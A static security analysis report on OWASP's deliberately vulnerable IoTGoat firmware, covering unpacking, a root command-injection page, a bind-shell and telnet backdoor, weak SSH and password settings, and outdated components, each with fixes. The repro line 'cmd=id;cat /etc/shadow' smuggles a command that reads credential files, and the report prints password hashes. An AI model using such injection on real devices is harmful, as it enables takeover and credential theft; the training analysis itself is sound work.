# 01 — OWASP IoTGoat (OpenWrt 18.06.2)

> **Scope:** publicly published training firmware — OWASP IoTGoat v1.0, a
> *deliberately vulnerable* image intended for exactly this kind of analysis.
> **Date:** 2026-12-12

## 1. Target
- **Project:** OWASP IoTGoat — https://github.com/OWASP/IoTGoat
- **Image:** `IoTGoat-x86.img.gz` → `IoTGoat-x86.img`
- **Base:** OpenWrt **18.06.2** `r7676-cddd7b4c77`, target `x86/generic`, arch `i386_pentium4`
- **SHA-256 (`.img.gz`):** `6237949316e1b7b1fcdb73cabd7458d4e2ea9db11034064b7b1c625867567be3`
- **SHA-256 (`.img`):**    `b9847dd4cda69ae575bd4765423ce0882cf4b655c876cbf9a27182e3ae0fe1ab`

## 2. Acquisition
Downloaded the official v1.0 release asset, recorded its hash, and worked on a copy.
```sh
curl -sSL -o IoTGoat-x86.img.gz \
  https://github.com/OWASP/IoTGoat/releases/download/v1.0/IoTGoat-x86.img.gz
shasum -a 256 IoTGoat-x86.img.gz
gunzip -k IoTGoat-x86.img.gz
```

## 3. Identify & unpack
```sh
file IoTGoat-x86.img            # DOS/MBR boot sector, 285,736,960 bytes
```
MBR partition table (parsed from offset 0x1BE):

| # | Type | Byte offset | Size  | Content |
|---|------|-------------|-------|---------|
| 1 | 0x83 | 262,144     | 16 MB | ext2 (kernel/boot) |
| 2 | 0x83 | 17,301,504  | 256 MB| **SquashFS rootfs** |

```sh
dd if=IoTGoat-x86.img of=part2-rootfs.bin bs=512 skip=33792 count=524288
file part2-rootfs.bin           # Squashfs 4.0, xz, 3,481,630 bytes, 1352 inodes
unsquashfs -d rootfs part2-rootfs.bin
```

## 4. Filesystem
- OpenWrt 18.06.2 userland, **LuCI** web UI served by **uhttpd** on `0.0.0.0:80` and `:443`.
- Boot: `/etc/inittab` → `/etc/init.d/rcS`; plus `/etc/rc.local` and `init.d` services
  (notably a custom `shellback` service, `START=95`).

## 5. Findings

### F1 — OS command injection as root (Critical)
**Where:** `usr/lib/lua/luci/controller/iotgoat/iotgoat.lua:11-18`
```lua
function webcmd()
    local cmd = http.formvalue("cmd")
    if cmd then
        local fp = io.popen(tostring(cmd).." 2>&1")   -- unsanitized → shell
        local result =  fp:read("*a")
        ...
        http.write(tostring(result))
```
The `cmd` HTTP parameter is passed straight into `io.popen` (a shell) with no
validation. The view `view/iotgoat/cmd.htm` ("Secret Developer Diagnostics Page")
posts to `admin/iotgoat/webcmd` and is described as *"Execute commands or scripts as
root."* uhttpd/LuCI run as root, so this is arbitrary command execution as root.
- **Impact:** full device takeover.
- **Repro:** `POST admin/iotgoat/webcmd` with `cmd=id;cat /etc/shadow`.
- **Aggravators:** `postcmd()` in `cmd.htm` sends no CSRF token → CSRF-able;
  output is reflected (only `<` escaped).
- **Fix:** never pass user input to a shell; use `nixio`/argument arrays with an
  allow-list; require auth + CSRF token; remove the diagnostics page from production.

### F2 — Persistent backdoor: bind shell + telnet (Critical)
**Binary:** `usr/bin/shellback` — ELF i386, musl; imports `socket/bind/listen/accept/dup2/execve`;
contains the string `"[***]Successfully Connected to IoTGoat's Backdoor[***]"` and
`/bin/busybox` → a classic bind shell.
**Started at boot** by `etc/rc.local`:
```sh
/usr/bin/shellback &
telnetd -p 65534 &
```
and persisted as a service: `etc/init.d/shellback` (`START=95`) + `etc/config/shellback`
(`option enabled 1`).
- **Impact:** unauthenticated remote shell; cleartext telnet on port **65534**.
- **Note:** `init.d/shellback` also runs `eval service_start "'$PROG' $duration"` with a
  config-sourced value.
- **Fix:** remove `shellback` binary, its init script and UCI config; drop the
  `rc.local` lines; never ship telnet.

### F3 — Root login over SSH with password enabled (High)
**Where:** `etc/config/dropbear`
```
option PasswordAuth 'on'
option RootPasswordAuth 'on'
option Port '22'
```
Combined with F4 (crackable root hash) this yields remote root over SSH.
- **Fix:** `RootPasswordAuth off`, prefer key-only auth (`PasswordAuth off`).

### F4 — Weak, crackable password hashes (High)
**Where:** `etc/shadow`
```
root:$1$Jl7H1VOG$Wgw2F/C.nLNTC.4pwDa4H1:...
iotgoatuser:$1$79bz0K8z$Ii6Q/if83F1QodGmkb4Ah.:...
```
Both use **`$1$` = MD5-crypt**, a fast, low-cost scheme. `root` has a set
(non-disabled) password. A full **rockyou** (14.3M) run with `john --format=md5crypt`
did **not** recover either plaintext, so the passwords themselves are non-trivial —
but MD5-crypt's low iteration cost still exposes them to larger wordlists, rule-based
mutation, or GPU cracking; the scheme is the weakness.
- **Fix:** disable `root` password (`!`/`*`); use a strong KDF (`$6$` SHA-512 / yescrypt);
  ship no default credentials.

### F5 — Outdated components with known CVEs (Medium)
Base OpenWrt 18.06.2 is end-of-life; bundled components are from 2017–2018.

| Component | Version | Evidence | Notes |
|-----------|---------|----------|-------|
| OpenWrt   | 18.06.2 | `etc/openwrt_release` | EOL branch |
| BusyBox   | 1.28.4  | `strings bin/busybox` | multiple post-1.28 CVEs |
| Dropbear  | 2017.75 | `strings usr/sbin/dropbear` | pre-2018 CVEs |
| mbedTLS   | 2.12.0  | `usr/lib/libmbedtls.so.2.12.0` | superseded, known CVEs |

- **Fix:** rebuild on a supported OpenWrt release; track component CVEs.

## 6. Verified non-issue
- `etc/dropbear/dropbear_rsa_host_key` is **empty (0 bytes)** → generated on first
  boot, **not** a shipped/hardcoded key. (Checked before reporting.)

## 7. Disclosure
Not applicable — IoTGoat is OWASP's intentionally vulnerable training firmware; every
finding above is planted by design. No third party is affected.

## 8. Dynamic analysis (deferred)
Static review above is complete. Live emulation was prepared but deferred: `qemu`
has no Homebrew bottle on this Intel macOS 15 (Tier-3) host and a from-source build
was not pursued. `run-qemu.sh` boots the image on any host with a working qemu; the
intended validation is to connect to the **unauthenticated** telnet backdoor
(`host:65534 → 192.168.1.1:65534`) and confirm **F2** live, without credentials.

## 9. Method summary (reusable)
`download → hash → file → parse MBR → dd partition → file → unsquashfs →
triage (passwd/shadow, rc.local, init.d, configs) → grep exec sinks → strings on
suspicious binaries → version/CVE cross-reference`.

## 10. References
- OWASP IoTGoat project & challenge list: https://github.com/OWASP/IoTGoat
